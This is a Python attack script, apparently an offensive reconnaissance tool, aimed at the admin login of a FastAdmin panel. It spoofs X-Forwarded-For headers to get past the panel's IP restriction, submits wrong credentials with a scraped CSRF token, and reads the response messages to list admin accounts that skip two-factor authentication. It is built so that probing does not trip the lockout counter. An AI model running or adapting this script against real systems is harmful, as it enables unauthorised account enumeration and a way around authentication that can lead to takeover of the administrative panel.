#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""FastAdmin GA-exemption oracle.

Checks which admin usernames skip the Google Authenticator gate WITHOUT
submitting a password attempt (so it never increments the admin lockout).

Usage:
  python3 ga_oracle.py --base http://TARGET:9990 --entry master.php \
      --xff 169.40.80.1 --users root,admin,kefu,service
  python3 ga_oracle.py --base ... --entry master.php --xff 169.40.80.1 \
      --file usernames.txt

Verdicts:
  GA        google code enforced (or username absent) - unified message
  NO_GA     GA skipped: account exists and is exempt  <-- interesting
  LOCKED    GA skipped but account locked for ~24h
"""
import argparse
import json
import re

import requests
import urllib3

urllib3.disable_warnings()


def probe(base, entry, xff, user):
    s = requests.Session()
    s.verify = False
    h = {"User-Agent": "Mozilla/5.0", "X-Forwarded-For": xff, "X-Real-IP": xff}
    s.headers.update(h)
    try:
        page = s.get("%s/%s/index/login" % (base, entry), timeout=15, allow_redirects=False)
    except Exception as e:
        return {"user": user, "verdict": "REQUEST_ERROR", "error": str(e)[:120]}
    m = re.search(r'name="__token__" value="([^"]+)"', page.text)
    if not m:
        return {"user": user, "verdict": "NO_LOGIN_PAGE", "status": page.status_code, "len": len(page.content)}
    data = {
        "__token__": m.group(1),
        "username": user,
        "password": "wrongpw123",
        "code": "000000",
        "keeplogin": "0",
    }
    try:
        rp = s.post("%s/%s/index/login" % (base, entry), data=data, timeout=15,
                    allow_redirects=False,
                    headers={"X-Requested-With": "XMLHttpRequest"})
    except Exception as e:
        return {"user": user, "verdict": "REQUEST_ERROR", "error": str(e)[:120]}
    t = rp.text
    if "谷歌" in t:
        verdict = "GA"
    elif "验证码" in t:
        verdict = "NO_GA"
    elif "1天" in t or "再尝试" in t:
        verdict = "LOCKED"
    else:
        verdict = "OTHER"
    return {"user": user, "verdict": verdict, "resp": t[:200]}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True, help="http://host:port")
    ap.add_argument("--entry", default="master.php", help="renamed admin entry, e.g. master.php")
    ap.add_argument("--xff", required=True, help="X-Forwarded-For value that passes the panel ACL")
    ap.add_argument("--users", default="", help="comma separated usernames")
    ap.add_argument("--file", default="", help="file with one username per line")
    args = ap.parse_args()

    users = [u.strip() for u in args.users.split(",") if u.strip()]
    if args.file:
        users += [u.strip() for u in open(args.file, encoding="utf-8") if u.strip()]
    if not users:
        users = ["root", "admin", "administrator", "system", "test", "kefu", "service"]

    hits = []
    for u in users:
        r = probe(args.base.rstrip("/"), args.entry.strip("/"), args.xff, u)
        print(json.dumps(r, ensure_ascii=False), flush=True)
        if r.get("verdict") in ("NO_GA", "LOCKED"):
            hits.append(u)
    print(json.dumps({"candidates": hits}, ensure_ascii=False))


if __name__ == "__main__":
    main()
